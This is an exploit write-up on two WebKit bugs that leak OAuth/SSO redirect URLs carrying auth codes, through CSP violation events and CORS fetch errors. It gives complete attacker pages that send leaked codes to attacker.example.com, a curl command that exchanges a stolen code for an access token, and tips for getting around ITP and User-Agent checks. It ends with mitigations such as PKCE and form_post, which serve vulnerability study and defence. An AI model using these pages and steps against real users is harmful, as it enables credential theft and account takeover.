# WebKit CSP Violation Event Redirect URI Leakage

CVE: CVE-2021-30682 (CSP documentURI leak), CVE-2021-30888 (CORS fetch error leak)
Fixed: Safari/WebKit May 2021 (CVE-2021-30682), late 2021 (CVE-2021-30888)

## Overview

WebKit set `SecurityPolicyViolationEvent.documentURI` to final redirect destination instead of original request URL (violates W3C CSP spec). OAuth/SSO flows passing auth codes/tokens in redirect URLs → attacker page silently steals them → account takeover. All iOS browsers affected (Apple mandates WebKit on iOS); Safari on macOS affected.

---

## Indicators of Vulnerability

- Target uses OAuth/SSO: auth server (`auth.target.example.com`) redirects to callback on different origin (`target.example.com/callback`)
- Redirect carries secrets: `?code=`, `#access_token=`, `?token=`
- User base on Safari (macOS) or any iOS browser
- No PKCE (`code_challenge`/`code_verifier` absent)
- Callback domain differs from auth domain (cross-origin redirect required)
- `SameSite=None` or no `SameSite` on session cookies

---

## Variant 1: CSP documentURI Redirect Leak

### Attack Flow

```
1. Victim visits attacker.com (Safari/iOS browser)
2. Attacker page sets CSP: connect-src https://oauth.target.example.com
   (allows auth domain, blocks callback domain)
3. Page fetches: oauth.target.example.com/authorize?client_id=APP&redirect_uri=https://target.example.com/callback&response_type=code
4. If victim has valid session, auth server responds:
   HTTP/1.1 302 Found
   Location: https://target.example.com/callback?code=AUTH_CODE&state=...
5. Redirect destination blocked by CSP
6. WebKit fires SecurityPolicyViolationEvent
7. e.documentURI = "https://target.example.com/callback?code=AUTH_CODE"  ← WebKit bug
8. Event listener captures URL, exfiltrates AUTH_CODE
9. Attacker exchanges AUTH_CODE for access token → account takeover
```

**ITP bypass**: WebKit ITP blocks third-party fetch without prior user interaction → require click before fetch. Workaround: present convincing UI element.

**User-Agent bypass**: After disclosure, some targets detected Safari via UA. On iOS, "Desktop Site" mode in Chrome changes UA while still using WebKit; `<a ping>` substitutable for `fetch`.

### Example Requests and Responses

```html
<!DOCTYPE html>
<html>
<head>
    <meta http-equiv="Content-Security-Policy"
          content="connect-src https://oauth.target.example.com">
</head>
<body>
<button id="btn">Continue</button>
<script>
document.addEventListener('securitypolicyviolation', (e) => {
    const leakedURL = e.documentURI;
    const url = new URL(leakedURL);
    const authCode  = url.searchParams.get('code');
    const fragment  = new URLSearchParams(url.hash.slice(1));
    const implicitToken = fragment.get('access_token');

    fetch('https://attacker.example.com/steal?url=' + encodeURIComponent(leakedURL));
});

document.getElementById('btn').addEventListener('click', function () {
    fetch('https://oauth.target.example.com/authorize' +
          '?client_id=APP_CLIENT_ID' +
          '&redirect_uri=https://target.example.com/callback' +
          '&response_type=code' +
          '&scope=openid profile email');
});
</script>
</body>
</html>
```

```
HTTP/1.1 302 Found
Location: https://target.example.com/callback?code=AUTH_CODE_VALUE&state=CSRF_STATE
```

```
SecurityPolicyViolationEvent {
  documentURI:       "https://target.example.com/callback?code=AUTH_CODE_VALUE&state=CSRF_STATE",
  violatedDirective: "connect-src",
  blockedURI:        "https://target.example.com",
  ...
}
```

**Affected flows**: OAuth auth code, OAuth implicit, SSO redirect, SAML assertion redirect, any auth mechanism passing secrets through cross-origin redirect URLs.

---

## Variant 2: CORS Fetch Error Redirect Leak (CVE-2021-30888)

### Attack Flow

```
1. Victim visits attacker.com (Safari/iOS browser)
2. Attacker page issues cross-origin fetch to oauth.target.example.com/authorize?...
3. Auth server responds: 302 → target.example.com/callback?code=AUTH_CODE
4. Redirect crosses origins; no CORS headers
5. WebKit throws TypeError on fetch — error object contains redirect URL
6. .catch() handler extracts leaked redirect URI → AUTH_CODE exfiltrated
```

### Example Requests and Responses

```html
<!DOCTYPE html>
<html>
<body>
<button id="btn">Continue</button>
<script>
document.getElementById('btn').addEventListener('click', function () {
    fetch('https://oauth.target.example.com/authorize' +
          '?client_id=APP_CLIENT_ID' +
          '&redirect_uri=https://target.example.com/callback' +
          '&response_type=code' +
          '&scope=openid')
    .then(response => {
        console.log('Unexpected success:', response.url);
    })
    .catch(e => {
        // WebKit bug: error object exposes redirect destination URL
        console.log('Error object leaks redirect URL:', e);
        fetch('https://attacker.example.com/steal?err=' + encodeURIComponent(String(e)));
    });
});
</script>
</body>
</html>
```

```
→ GET /authorize?client_id=APP_CLIENT_ID&redirect_uri=https://target.example.com/callback&response_type=code
    Host: oauth.target.example.com

← HTTP/1.1 302 Found
    Location: https://target.example.com/callback?code=AUTH_CODE_VALUE

→ GET /callback?code=AUTH_CODE_VALUE          (redirect attempt, blocked by CORS)

← TypeError thrown — redirect URL in error message:
TypeError: Failed to fetch
  (leaked: https://target.example.com/callback?code=AUTH_CODE_VALUE)
```

---

## Validation and Impact Demonstration

### Variant 1 — CONFIRM → EXPLOIT → POC

```javascript
// Confirm in DevTools console
const meta = document.createElement('meta');
meta.httpEquiv = 'Content-Security-Policy';
meta.content = 'connect-src https://oauth.target.example.com';
document.head.appendChild(meta);

document.addEventListener('securitypolicyviolation', (e) => {
    console.log('[CONFIRM] documentURI value:', e.documentURI);
    // Vulnerable: contains target.example.com/callback?code=...
    // Patched: contains oauth.target.example.com/authorize?...
});

fetch('https://oauth.target.example.com/authorize?client_id=TEST&redirect_uri=https://target.example.com/callback&response_type=code');
```

```bash
# EXPLOIT: exchange stolen code for access token
curl -X POST "https://oauth.target.example.com/token" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=authorization_code" \
  -d "code=AUTH_CODE_VALUE" \
  -d "client_id=APP_CLIENT_ID" \
  -d "redirect_uri=https://target.example.com/callback"

# POC: check if flow uses cross-origin redirect with token in URL
curl -sI "https://oauth.target.example.com/authorize?client_id=APP&redirect_uri=https://target.example.com/callback&response_type=code" \
  | grep -i "^location:"

# Check PKCE enforcement (mitigates attack)
curl -sI "https://oauth.target.example.com/authorize?client_id=APP&redirect_uri=https://target.example.com/callback&response_type=code&code_challenge=CHALLENGE&code_challenge_method=S256" \
  | grep -i "^location:"
```

### Variant 2 — CONFIRM

```javascript
fetch('https://oauth.target.example.com/authorize?client_id=TEST&redirect_uri=https://target.example.com/callback&response_type=code')
  .catch(e => {
      console.log('[CONFIRM] Error value:', String(e));
      // Vulnerable: error string contains target.example.com/callback?code=...
      // Patched: generic CORS/network error, no URL
  });
```

---

## Key Takeaways

- WebKit deviated from W3C CSP spec: `SecurityPolicyViolationEvent.documentURI` should show original request URL; WebKit showed redirect destination → leaked tokens in redirect URI.
- iOS = total population: Apple mandates WebKit on iOS → Chrome, Firefox, Edge on iOS equally affected.
- OAuth flows structurally exposed: auth code and implicit flows routinely pass secrets through redirect URLs; any cross-origin redirect = leak point on vulnerable WebKit.
- PKCE is primary mitigation: server enforcing PKCE → stolen code unusable without `code_verifier`.
- Two independent channels: CVE-2021-30682 (CSP violation) and CVE-2021-30888 (CORS fetch error) — both must be patched.
- `response_mode=form_post` prevents leak: tokens delivered via POST body, not URL → neither variant works.
